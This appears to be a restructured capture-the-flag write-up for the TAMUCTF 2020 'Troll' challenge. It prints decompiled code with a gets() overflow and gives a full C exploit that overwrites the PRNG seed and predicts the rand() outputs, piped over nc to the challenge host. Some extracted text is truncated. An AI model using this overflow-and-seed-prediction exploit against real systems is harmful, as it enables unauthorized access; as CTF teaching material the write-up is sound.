# Troll

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C5D1B27BB01DA9DF`
> Repository: apoirrier/CTFs-writeups
> Original path: TAMUCTF2020/PWN/Troll.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TAMUCTF2020/PWN/Troll.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** TAMUCTF 2020
**Difficulty:** 

## Description

There's a troll who thinks his challenge won't be solved until the heat death of the universe. nc challenges.tamuctf.com 4765 Binary of the server is given.

## Concept

Reproduce the documented solution for Troll and recover the flag.

## Objective

Reproduce the documented solution for Troll and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Solution
- Buffer overflow
- Full exploit
- Full exploit (command 2)

## Tools

netcat, file, ghidra

## Phases

### exploitation: Solution

Let's reverse the code using Ghidra. So, after asking for the user's name, the program asks the user to guess 100 numbers from 1 to 100 000, which are chosen randomly at runtime by the program. If the user succeeds, then he gets the flag. How can we predict the numbers chosen by the program?

```c
undefined8 main(void)
{
  int iVar1;
  char local_98 [64];
  char local_58 [44];
  int local_2c;
  FILE *local_28;
  int local_1c;
  time_t local_18;
  int local_c;
  
  setvbuf(stdout,(char *)0x2,0,0);
  local_18 = time((time_t *)0x0);
  puts("Who goes there?");
  gets(local_58);
  printf("Welcome to my challenge, %s. No one has ever succeeded before. Will you be thefirst?\n",
         local_58);
  srand((uint)local_18);
  local_c = 0;
  while( true ) {
    if (99 < local_c) {
      puts("You\'ve guessed all of my numbers. Here is your reward.");
      local_28 = fopen("flag.txt","r");
      if (local_28 != (FILE *)0x0) {
        fgets(local_98,0x40,local_28);
        puts(local_98);
      }
      puts("Goodbye.");
      return 0;
    }
    iVar1 = rand();
    local_1c = iVar1 % 100000 + 1;
    puts("I am thinking of a number from 1-100000. What is it?");
    __isoc99_scanf(&DAT_001020a5,&local_2c);
    if (local_1c != local_2c) break;
    puts("Impressive.");
    local_c = local_c + 1;
  }
  puts("You have failed. Goodbye.");
  return 0;
}
```

### analysis: Buffer overflow

Hopefully, the program asks for the user's name between the moment it reads the server time and the moment it feeds the seed into the pseudo random generator. Moreover, it uses gets, which is vulnerable to buffer overflow. Therefore we can overflow the name buffer to fill the seed variable with a chosen value (let's take 0 for instance). This will allow us to predict the chosen values. Variables are declared (and placed on the stack) in this order: The name buffer is local_58, and the seed varia

```c
int iVar1;
char local_98 [64];
char local_58 [44];
int local_2c;
FILE *local_28;
int local_1c;
time_t local_18;
int local_c;
```

### exploitation: Full exploit

The exploit is therefore as follow: overflow the buffer to fill the seed variable. This is done by injecting 68 null bytes. initialise a local pseudo random generator with seed 0, and feed the same random numbers to the program. This can be performed with the following c program: Compile the program with Then run the program and pipe its output to the remote server Flag:

```c
#include  
#include  
  
int main () 
{ 
    int i;
      
    srand(0); 

    for(i = 0; i<68; i++)
        printf("%c", 0);
    printf("\n");
    
    for (i = 0; i < 100; i++)
    {
        printf("%d\n", rand() % 100000 + 1); 
    }
      
    return 0; 
}
```

### exploitation: Full exploit (command 2)

The exploit is therefore as follow: overflow the buffer to fill the seed variable. This is done by injecting 68 null bytes. initialise a local pseudo random generator with seed 0, and feed the same random numbers to the program. This can be performed with the following c program: Compile the program with Then run the program and pipe its output to the remote server Flag:

```bash
gcc srand_attack.c -o srand_attack
```

### exploitation: Full exploit (command 3)

The exploit is therefore as follow: overflow the buffer to fill the seed variable. This is done by injecting 68 null bytes. initialise a local pseudo random generator with seed 0, and feed the same random numbers to the program. This can be performed with the following c program: Compile the program with Then run the program and pipe its output to the remote server Flag:

```bash
./srand_attack | nc challenges.tamuctf.com 4765
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `TAMUCTF2020/PWN/Troll.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TAMUCTF2020/PWN/Troll.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
